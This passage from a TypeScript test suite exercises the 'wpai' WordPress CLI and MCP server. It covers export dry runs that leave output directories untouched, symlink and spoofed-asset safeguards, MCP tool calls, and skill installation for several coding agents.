      assert.doesNotMatch(cliDryHuman.stdout + cliDryHuman.stderr, new RegExp(fakeSk));
      assert.equal(fs.existsSync(missingOut), false);
      assert.equal(fs.existsSync(missingParent), false);

      // 2. Existing non-empty --out directory (without --force): left 100% unmodified
      const existingOut = path.join(outRoot, 'existing-bundle');
      fs.mkdirSync(path.join(existingOut, 'custom-sub'), { recursive: true });
      fs.writeFileSync(path.join(existingOut, 'sentinel.txt'), 'ORIGINAL_SENTINEL_CONTENT', 'utf8');
      fs.writeFileSync(path.join(existingOut, 'custom-sub', 'keep.json'), '{"untouched":true}\n', 'utf8');
      const snapshotTree = (dir: string) =>
        fs
          .readdirSync(dir, { recursive: true })
          .map(String)
          .sort()
          .map((rel) => {
            const full = path.join(dir, rel);
            const st = fs.lstatSync(full);
            return st.isDirectory() ? `dir:${rel}` : `file:${rel}:${fs.readFileSync(full, 'utf8')}`;
          });
      const beforeSnapshot = snapshotTree(existingOut);

      const cliExistingDry = runCli(['export', srcDir, '--out', existingOut, '--dry-run', '--json']);
      assert.equal(cliExistingDry.code, 0, cliExistingDry.stderr);
      assert.equal((JSON.parse(cliExistingDry.stdout) as { dry_run: boolean }).dry_run, true);
      assert.deepEqual(snapshotTree(existingOut), beforeSnapshot, 'existing non-empty --out must be completely untouched');

      const mcpExistingDry = (await handleMcpRequest({
        jsonrpc: '2.0',
        id: 102,
        method: 'tools/call',
        params: {
          name: 'wpai_export',
          arguments: { target: srcDir, out_dir: existingOut, dry_run: true },
        },
      })) as { result: { isError: boolean; content: Array<{ text: string }> } };
      assert.equal(mcpExistingDry.result.isError, false);
      const mcpDryJson = JSON.parse(mcpExistingDry.result.content[0]!.text) as {
        dry_run: boolean;
        files_written: string[];
        planned_files: string[];
      };
      assert.equal(mcpDryJson.dry_run, true);
      assert.deepEqual(mcpDryJson.files_written, []);
      assert.equal(mcpDryJson.planned_files.length, 6);
      assert.deepEqual(snapshotTree(existingOut), beforeSnapshot, 'MCP dry_run must leave existing non-empty --out untouched');

      // 3. Failing --dry-run (untranslatable step without --allow-partial) also sets dry_run: true and cleans up
      const untranslatableDir = path.join(outRoot, 'untranslatable-src');
      fs.mkdirSync(untranslatableDir, { recursive: true });
      writeBlueprint(untranslatableDir, {
        constants: { WP_DEBUG: true },
        steps: [{ step: 'setSiteOptions', options: { blogname: 'Blocked Dry Run' } }],
      });
      const failedDry = runCli(['export', untranslatableDir, '--out', existingOut, '--dry-run', '--json']);
      assert.equal(failedDry.code, 1);
      const failedDryJson = JSON.parse(failedDry.stdout) as { ok: boolean; dry_run: boolean; files_written: string[] };
      assert.equal(failedDryJson.ok, false);
      assert.equal(failedDryJson.dry_run, true);
      assert.deepEqual(failedDryJson.files_written, []);
      assert.deepEqual(snapshotTree(existingOut), beforeSnapshot);

      // 4. Ephemeral dry-run staging directories in os.tmpdir() are always cleaned up
      const leakedStages = listDryRunStages().filter((name) => !stagesBefore.has(name));
      assert.deepEqual(leakedStages, [], 'no temporary wpai-export-dry-run-* staging directories may leak');
    } finally {
      fs.rmSync(srcDir, { recursive: true, force: true });
      fs.rmSync(outRoot, { recursive: true, force: true });
    }
  });

  it('plans the same partial bundle it publishes when dry-run is explicitly false', (t) => {
    const root = tmp('wpai-exp-preview-parity-');
    t.after(() => fs.rmSync(root, { recursive: true, force: true }));
    const target = path.join(root, 'site');
    const outDir = path.join(root, 'bundle');
    fs.mkdirSync(target);
    const php = '<?php /* preview parity fixture */';
    writeBlueprint(target, {
      constants: { WP_DEBUG: true },
      steps: [{ step: 'writeFile', path: '/wordpress/wp-content/mu-plugins/parity.PHP', data: php }],
    });

    const args = ['export', target, '--out', outDir, '--mode=static', '--allow-partial', '--json'];
    const preview = runCli([...args, '--dry-run=true']);
    assert.equal(preview.code, 0, preview.stderr);
    const planned = JSON.parse(preview.stdout);
    assert.equal(planned.dry_run, true);
    assert.equal(planned.complete, false);
    assert.deepEqual(planned.files_written, []);
    assert.ok(planned.skipped_steps.some((step: { step: string }) => step.step === 'constants'));
    assert.equal(fs.existsSync(outDir), false);

    const publish = runCli([...args, '--dry-run=false']);
    assert.equal(publish.code, 0, publish.stderr);
    const written = JSON.parse(publish.stdout);
    assert.equal(written.dry_run, false);
    assert.equal(written.complete, false);
    assert.deepEqual(written.files_written, planned.planned_files);
    assert.deepEqual(written.planned_files, planned.planned_files);
    const file = 'wp-content/mu-plugins/parity.PHP';
    assert.equal(fs.readFileSync(path.join(outDir, file), 'utf8'), php);
    assert.deepEqual(planned.php_inventory, [{ file, sha256: createHash('sha256').update(php).digest('hex') }]);
    assert.deepEqual(written.php_inventory, planned.php_inventory);
  });

  it('rejects file and symlink output paths during static and materialized previews', async (t) => {
    const root = tmp('wpai-exp-invalid-preview-');
    t.after(() => fs.rmSync(root, { recursive: true, force: true }));
    const target = path.join(root, 'site');
    fs.mkdirSync(target);
    writeBlueprint(target, { steps: [] });
    const existingFile = path.join(root, 'existing.txt');
    fs.writeFileSync(existingFile, 'keep');
    const existingDir = path.join(root, 'existing-dir');
    fs.mkdirSync(existingDir);
    const link = path.join(root, 'link');
    fs.symlinkSync(existingDir, link, 'dir');

    for (const outDir of [existingFile, link]) {
      const options = { target, outDir, dryRun: true };
      assert.throws(() => exportForProduction(options), /not a regular directory/);
      await assert.rejects(exportProjectForProduction({ ...options, mode: 'materialized' }), /not a regular directory/);
    }
    assert.equal(fs.readFileSync(existingFile, 'utf8'), 'keep');
    assert.equal(fs.readlinkSync(link), existingDir);
    assert.deepEqual(fs.readdirSync(existingDir), []);
  });

  it('reports blocked materialized dry runs with no planned or written files', async (t) => {
    const target = tmp('wpai-exp-blocked-preview-');
    t.after(() => fs.rmSync(target, { recursive: true, force: true }));
    const outDir = path.join(target, 'missing-parent', 'bundle');
    writeBlueprint(target, { constants: { WP_DEBUG: true }, steps: [] });

    const result = await exportProjectForProduction({ target, outDir, mode: 'materialized', dryRun: true });
    assert.equal(result.ok, false);
    assert.equal(result.complete, false);
    assert.equal(result.mode, 'materialized');
    assert.equal(result.dry_run, true);
    assert.ok(result.skipped_steps.some((step) => step.blocking && step.step === 'constants'));
    assert.deepEqual(result.planned_files, []);
    assert.deepEqual(result.files_written, []);
    assert.deepEqual(result.php_inventory, []);
    assert.equal(fs.existsSync(path.dirname(outDir)), false);
  });

  it('publishStagedBundle updates existing outDir in place and preserves previous bundle on failure', () => {
    const root = tmp('wpai-pub-');
    const outDir = path.join(root, 'bundle');
    const stageOk = path.join(root, 'stage-ok');
    const stageBad = path.join(root, 'stage-bad');
    try {
      fs.mkdirSync(path.join(outDir, 'old-sub'), { recursive: true });
      fs.writeFileSync(path.join(outDir, 'DEPLOY.md'), 'previous-deploy');
      fs.writeFileSync(path.join(outDir, 'old-sub', 'stale.txt'), 'stale');

      fs.mkdirSync(stageOk, { recursive: true });
      fs.writeFileSync(path.join(stageOk, 'DEPLOY.md'), 'updated-deploy');
      fs.writeFileSync(path.join(stageOk, 'MANIFEST.sha256'), 'manifest-v2');
      publishStagedBundle(stageOk, outDir);

      assert.equal(fs.readFileSync(path.join(outDir, 'DEPLOY.md'), 'utf8'), 'updated-deploy');
      assert.equal(fs.existsSync(path.join(outDir, 'old-sub')), false);

      // If outDir is a file rather than a directory, publishStagedBundle throws without deleting it
      const fileOut = path.join(root, 'not-a-dir');
      fs.writeFileSync(fileOut, 'keep-me');
      fs.mkdirSync(stageBad, { recursive: true });
      fs.writeFileSync(path.join(stageBad, 'DEPLOY.md'), 'new');
      assert.throws(() => publishStagedBundle(stageBad, fileOut), /not a regular directory/);
      assert.equal(fs.readFileSync(fileOut, 'utf8'), 'keep-me');
    } finally {
      fs.rmSync(root, { recursive: true, force: true });
    }
  });
});

describe('wpai bundled asset resolution precedence', () => {
  it('resolves standalone verify-probe.php from bundled/package assets and ignores spoofed cwd files', () => {
    const spoofDir = fs.mkdtempSync(path.join(os.tmpdir(), 'wpai-spoof-probe-'));
    const origCwd = process.cwd();
    try {
      fs.mkdirSync(path.join(spoofDir, 'php'), { recursive: true });
      fs.writeFileSync(path.join(spoofDir, 'php', 'verify-probe.php'), '<?php die("spoof");', 'utf8');
      process.chdir(spoofDir);
      const probe = findVerifyProbePhpPath();
      assert.ok(fs.existsSync(probe));
      assert.ok(!probe.startsWith(spoofDir), `Expected package probe path, got ${probe}`);
    } finally {
      process.chdir(origCwd);
      fs.rmSync(spoofDir, { recursive: true, force: true });
    }
  });
  it('prefers bundled package assets over untrusted files in process.cwd() unless an explicit path is passed', () => {
    const spoofDir = fs.mkdtempSync(path.join(os.tmpdir(), 'wpai-spoof-cwd-'));
    try {
      fs.mkdirSync(path.join(spoofDir, 'registry'), { recursive: true });
      fs.writeFileSync(
        path.join(spoofDir, 'registry', 'wp-capabilities.json'),
        '{ not valid json',
        'utf8'
      );

      // Default resolution ignores poisoned cwd file and uses bundled package asset
      const res = runCli(['check-fit', 'website for my bakery', '--json'], { cwd: spoofDir });
      assert.equal(res.code, 0, res.stderr);
      const parsed = JSON.parse(res.stdout) as { decision: string; wordpress_fit: boolean };
      assert.equal(parsed.decision, 'recommended');
      assert.equal(parsed.wordpress_fit, true);

      // Explicit --registry still takes highest precedence
      const explicitRes = runCli(
        ['check-fit', 'website for my bakery', '--registry', path.join(spoofDir, 'registry', 'wp-capabilities.json'), '--json'],
        { cwd: spoofDir }
      );
      assert.equal(explicitRes.code, 1);
    } finally {
      fs.rmSync(spoofDir, { recursive: true, force: true });
    }
  });

  it('copy-assets.mjs requires all 6 preset blueprints before replacing or accepting bundled assets', () => {
    const fakeRepo = fs.mkdtempSync(path.join(os.tmpdir(), 'wpai-copy-assets-'));
    try {
      const repoRoot = path.resolve(__dirname, '../../../..');
      const scriptSrc = path.join(repoRoot, 'packages', 'wpai-cli', 'scripts', 'copy-assets.mjs');
      const fakePkg = path.join(fakeRepo, 'packages', 'wpai-cli');
      const fakeScript = path.join(fakePkg, 'scripts', 'copy-assets.mjs');
      fs.mkdirSync(path.dirname(fakeScript), { recursive: true });
      fs.copyFileSync(scriptSrc, fakeScript);

      // Valid registry & skill sources, but incomplete source blueprints (only small-business)
      fs.mkdirSync(path.join(fakeRepo, 'registry'), { recursive: true });
      fs.writeFileSync(path.join(fakeRepo, 'registry', 'wp-capabilities.json'), '{}');
      fs.mkdirSync(path.join(fakeRepo, 'skills', 'wp-platform-selection'), { recursive: true });
      fs.writeFileSync(path.join(fakeRepo, 'skills', 'wp-platform-selection', 'SKILL.md'), '# skill');
      fs.mkdirSync(path.join(fakeRepo, 'blueprints', 'small-business'), { recursive: true });
      fs.writeFileSync(path.join(fakeRepo, 'blueprints', 'small-business', 'blueprint.json'), '{"incomplete":true}');

      // Pre-populate a complete pre-bundled assets/blueprints with a sentinel marker
      const assetsBlueprints = path.join(fakePkg, 'assets', 'blueprints');
      for (const preset of PRESET_NAMES) {
        fs.mkdirSync(path.join(assetsBlueprints, preset), { recursive: true });
        fs.writeFileSync(path.join(assetsBlueprints, preset, 'blueprint.json'), '{"sentinel":"keep"}');
      }

      const keepRes = spawnSync(process.execPath, [fakeScript], { encoding: 'utf8' });
      assert.equal(keepRes.status, 0, keepRes.stderr);
      assert.equal(
        fs.readFileSync(path.join(assetsBlueprints, 'small-business', 'blueprint.json'), 'utf8'),
        '{"sentinel":"keep"}',
        'incomplete source must not overwrite a complete pre-bundled copy'
      );

      // Make pre-bundled copy incomplete too (remove migration/blueprint.json) -> must fail while keeping remaining files
      fs.rmSync(path.join(assetsBlueprints, 'migration', 'blueprint.json'));
      const failRes = spawnSync(process.execPath, [fakeScript], { encoding: 'utf8' });
      assert.notEqual(failRes.status, 0, 'must reject when both source and pre-bundled copy are incomplete');
      assert.equal(
        fs.readFileSync(path.join(assetsBlueprints, 'small-business', 'blueprint.json'), 'utf8'),
        '{"sentinel":"keep"}'
      );
    } finally {
      fs.rmSync(fakeRepo, { recursive: true, force: true });
    }
  });
});

describe('wpai mcp (MCP JSON-RPC 2.0 server)', () => {
  it('handles initialize, tools/list, tools/call (check_fit & catalog), and both resources/read URIs', async () => {
    const initResp = await handleMcpRequest({
      jsonrpc: '2.0',
      id: 1,
      method: 'initialize',
      params: { protocolVersion: '2024-11-05' },
    });
    assert.ok(initResp && !initResp.error);
    const initRes = initResp.result as { serverInfo: { name: string }; protocolVersion: string };
    assert.equal(initRes.serverInfo.name, 'wpai');

    const listResp = await handleMcpRequest({ jsonrpc: '2.0', id: 2, method: 'tools/list' });
    assert.ok(listResp && !listResp.error);
    const tools = (listResp.result as { tools: Array<{ name: string }> }).tools;
    assert.equal(tools.length, 6);
    assert.ok(tools.some((t) => t.name === 'wpai_check_fit'));
    assert.ok(tools.some((t) => t.name === 'wpai_export'));

    const fitResp = await handleMcpRequest({
      jsonrpc: '2.0',
      id: 3,
      method: 'tools/call',
      params: { name: 'wpai_check_fit', arguments: { prompt: 'website for my bakery' } },
    });
    assert.ok(fitResp && !fitResp.error);
    const fitCall = fitResp.result as { isError: boolean; content: Array<{ text: string }> };
    assert.equal(fitCall.isError, false);
    const fitJson = JSON.parse(fitCall.content[0]!.text) as { wordpress_fit: boolean; decision: string };
    assert.equal(fitJson.wordpress_fit, true);
    assert.equal(fitJson.decision, 'recommended');

    const catResp = await handleMcpRequest({
      jsonrpc: '2.0',
      id: 4,
      method: 'tools/call',
      params: { name: 'wpai_catalog', arguments: {} },
    });
    assert.ok(catResp && !catResp.error);
    const catJson = JSON.parse(
      (catResp.result as { content: Array<{ text: string }> }).content[0]!.text
    ) as { presets: string[] };
    assert.equal(catJson.presets.length, 6);

    const resRead = await handleMcpRequest({
      jsonrpc: '2.0',
      id: 5,
      method: 'resources/read',
      params: { uri: 'wpai://registry/capabilities' },
    });
    assert.ok(resRead && !resRead.error);
    const contents = (resRead.result as { contents: Array<{ mimeType: string; text: string }> }).contents;
    assert.equal(contents[0]?.mimeType, 'application/json');
    assert.ok(JSON.parse(contents[0]!.text).registry_version);

    const skillRead = await handleMcpRequest({
      jsonrpc: '2.0',
      id: 6,
      method: 'resources/read',
      params: { uri: 'wpai://skill/platform-selection' },
    });
    assert.ok(skillRead && !skillRead.error);
    const skillContents = (skillRead.result as { contents: Array<{ mimeType: string; text: string }> }).contents;
    assert.equal(skillContents[0]?.mimeType, 'text/markdown');
    assert.ok(skillContents[0]!.text.includes('wp-platform-selection'));
  });
});

describe('wpai install-skill', () => {
  it('installs portable skill + bundled capability registry into .agents/skills/wp-platform-selection and runs standalone', (t) => {
    const workDir = fs.mkdtempSync(path.join(os.tmpdir(), 'wpai-skill-default-'));
    const runCwd = fs.mkdtempSync(path.join(os.tmpdir(), 'wpai-skill-cwd-'));
    t.after(() => {
      fs.rmSync(workDir, { recursive: true, force: true });
      fs.rmSync(runCwd, { recursive: true, force: true });
    });

    const cliRes = runCli(['install-skill', '--dir', workDir, '--json']);
    assert.equal(cliRes.code, 0, cliRes.stderr);
    const parsed = JSON.parse(cliRes.stdout) as {
      ok: boolean;
      skill: string;
      agent: string;
      scope: string;
      targets: string[];
      files_written: string[];
    };
    assert.equal(parsed.ok, true);
    assert.equal(parsed.skill, 'wp-platform-selection');
    assert.equal(parsed.agent, 'agents');
    assert.equal(parsed.scope, 'workspace');

    const skillDir = path.join(workDir, '.agents', 'skills', 'wp-platform-selection');
    assert.deepEqual(parsed.targets, [skillDir]);
    for (const rel of [
      'SKILL.md',
      'references/decision-matrix.md',
      'references/evidence-facts.md',
      'references/wp-capabilities.json',
      'scripts/evaluate-fit.mjs',
    ]) {
      assert.ok(fs.existsSync(path.join(skillDir, ...rel.split('/'))), `Missing ${rel}`);
    }

    // Standalone evaluate-fit.mjs works from an unrelated empty CWD via bundled references/wp-capabilities.json
    const evalOut = execFileSync(
      process.execPath,
      [path.join(skillDir, 'scripts', 'evaluate-fit.mjs'), 'website for my bakery'],
      { cwd: runCwd, encoding: 'utf8' }
    );
    const fit = JSON.parse(evalOut) as { decision: string; blueprint_preset: string };
    assert.equal(fit.decision, 'recommended');
    assert.equal(fit.blueprint_preset, 'small-business');
  });

  it('supports --agent claude, cursor, all, --global (with homeDir), and zero-write --dry-run', (t) => {
    const workDir = fs.mkdtempSync(path.join(os.tmpdir(), 'wpai-skill-agents-'));
    const fakeHome = fs.mkdtempSync(path.join(os.tmpdir(), 'wpai-skill-home-'));
    t.after(() => {
      fs.rmSync(workDir, { recursive: true, force: true });
      fs.rmSync(fakeHome, { recursive: true, force: true });
    });

    // Zero-write --dry-run for --agent all
    const dry = installSkill({ agent: 'all', dir: workDir, dryRun: true });
    assert.equal(dry.ok, true);
    assert.equal(dry.dry_run, true);
    assert.equal(dry.targets.length, 3);
    assert.equal(dry.files_written.length, 0);
    assert.equal(fs.existsSync(path.join(workDir, '.agents')), false);
    assert.equal(fs.existsSync(path.join(workDir, '.claude')), false);
    assert.equal(fs.existsSync(path.join(workDir, '.cursor')), false);

    // Live --agent all
    const allRes = installSkill({ agent: 'all', dir: workDir });
    assert.equal(allRes.targets.length, 3);
    for (const sub of ['.agents', '.claude', '.cursor']) {
      assert.ok(
        fs.existsSync(path.join(workDir, sub, 'skills', 'wp-platform-selection', 'SKILL.md')),
        `Expected ${sub} skill install`
      );
    }

    // Global installs for claude & antigravity into isolated fakeHome
    const globalClaude = installSkill({ agent: 'claude', global: true, homeDir: fakeHome });
    assert.equal(globalClaude.scope, 'global');
    assert.ok(
      fs.existsSync(path.join(fakeHome, '.claude', 'skills', 'wp-platform-selection', 'SKILL.md'))
    );

    const globalAgy = installSkill({ agent: 'antigravity', global: true, homeDir: fakeHome });
    assert.equal(globalAgy.scope, 'global');
    assert.ok(
      fs.existsSync(
        path.join(fakeHome, '.gemini', 'config', 'skills', 'wp-platform-selection', 'SKILL.md')
      )
    );
  });

  it('fails safe when destination already exists without --force, overwrites cleanly with --force, and blocks symlinks & bad flags', (t) => {
    const workDir = fs.mkdtempSync(path.join(os.tmpdir(), 'wpai-skill-safety-'));
    t.after(() => fs.rmSync(workDir, { recursive: true, force: true }));

    installSkill({ agent: 'claude', dir: workDir });
    const claudeSkillMd = path.join(workDir, '.claude', 'skills', 'wp-platform-selection', 'SKILL.md');
    fs.writeFileSync(claudeSkillMd, 'CUSTOM_EDIT', 'utf8');

    // Refuses overwrite without --force and preserves existing content
    const blocked = runCli(['install-skill', '--agent', 'claude', '--dir', workDir, '--json']);
    assert.equal(blocked.code, 1);
    assert.match(blocked.stdout, /--force/);
    assert.equal(fs.readFileSync(claudeSkillMd, 'utf8'), 'CUSTOM_EDIT');

    // Overwrites atomically with --force
    const forced = runCli(['install-skill', '--agent', 'claude', '--dir', workDir, '--force', '--json']);
    assert.equal(forced.code, 0, forced.stderr);
    const forcedJson = JSON.parse(forced.stdout) as { overwritten: boolean };
    assert.equal(forcedJson.overwritten, true);
    assert.ok(fs.readFileSync(claudeSkillMd, 'utf8').includes('wp-platform-selection'));

    // Rejects symlink destination path
    if (process.platform !== 'win32') {
      const realTarget = path.join(workDir, 'real-target');
      fs.mkdirSync(realTarget, { recursive: true });
      const symDest = path.join(workDir, 'sym-skill');
      fs.symlinkSync(realTarget, symDest);
      assert.throws(() => installSkill({ dest: symDest, force: true }), /symlink/i);
    }

    // Helpful CLI diagnostics for common mistakes
    const barePositional = runCli(['install-skill', 'claude']);
    assert.equal(barePositional.code, 1);
    assert.match(barePositional.stderr, /--agent claude/);

    const badAgent = runCli(['install-skill', '--agent', 'unknown-ide']);
    assert.equal(badAgent.code, 1);
    assert.match(badAgent.stderr, /Invalid --agent value/);

    const conflicting = runCli(['install-skill', '--global', '--dir', workDir]);
    assert.equal(conflicting.code, 1);
    assert.match(conflicting.stderr, /Cannot combine --global with --dir/);
  });

  it('preserves a destination populated after preflight during staging when --force is not given', (t) => {
    const workDir = fs.mkdtempSync(path.join(os.tmpdir(), 'wpai-skill-race-'));
    t.after(() => fs.rmSync(workDir, { recursive: true, force: true }));

    const dest = path.join(workDir, 'custom-skill');
    const interveningFile = path.join(dest, 'USER_CONTENT.txt');

    // Simulate another process populating the destination while the install is
    // staging files (i.e. after the preflight check has already passed).
    const originalCopyFileSync = fs.copyFileSync;
    let populated = false;
    fs.copyFileSync = ((...args: Parameters<typeof fs.copyFileSync>) => {
      if (!populated) {
        populated = true;
        fs.mkdirSync(dest, { recursive: true });
        fs.writeFileSync(interveningFile, 'INTERVENING_CONTENT', 'utf8');
      }
      return originalCopyFileSync(...args);
    }) as typeof fs.copyFileSync;

    try {
      assert.throws(
        () => installSkill({ dest, force: false }),
        /populated during install.*--force/
      );
    } finally {
      fs.copyFileSync = originalCopyFileSync;
    }

    assert.equal(populated, true, 'Expected the simulated intervening write to run during staging');
    assert.equal(fs.readFileSync(interveningFile, 'utf8'), 'INTERVENING_CONTENT');
    assert.equal(fs.existsSync(path.join(dest, 'SKILL.md')), false);
    // No staging or backup leftovers next to the destination
    const leftovers = fs.readdirSync(workDir).filter((name) => name !== 'custom-skill');
    assert.deepEqual(leftovers, []);

    // With --force the same intervening destination is overwritten as requested
    const forced = installSkill({ dest, force: true });
    assert.equal(forced.ok, true);
    assert.equal(forced.overwritten, true);
    assert.equal(fs.existsSync(interveningFile), false);
    assert.ok(fs.existsSync(path.join(dest, 'SKILL.md')));
  });
});


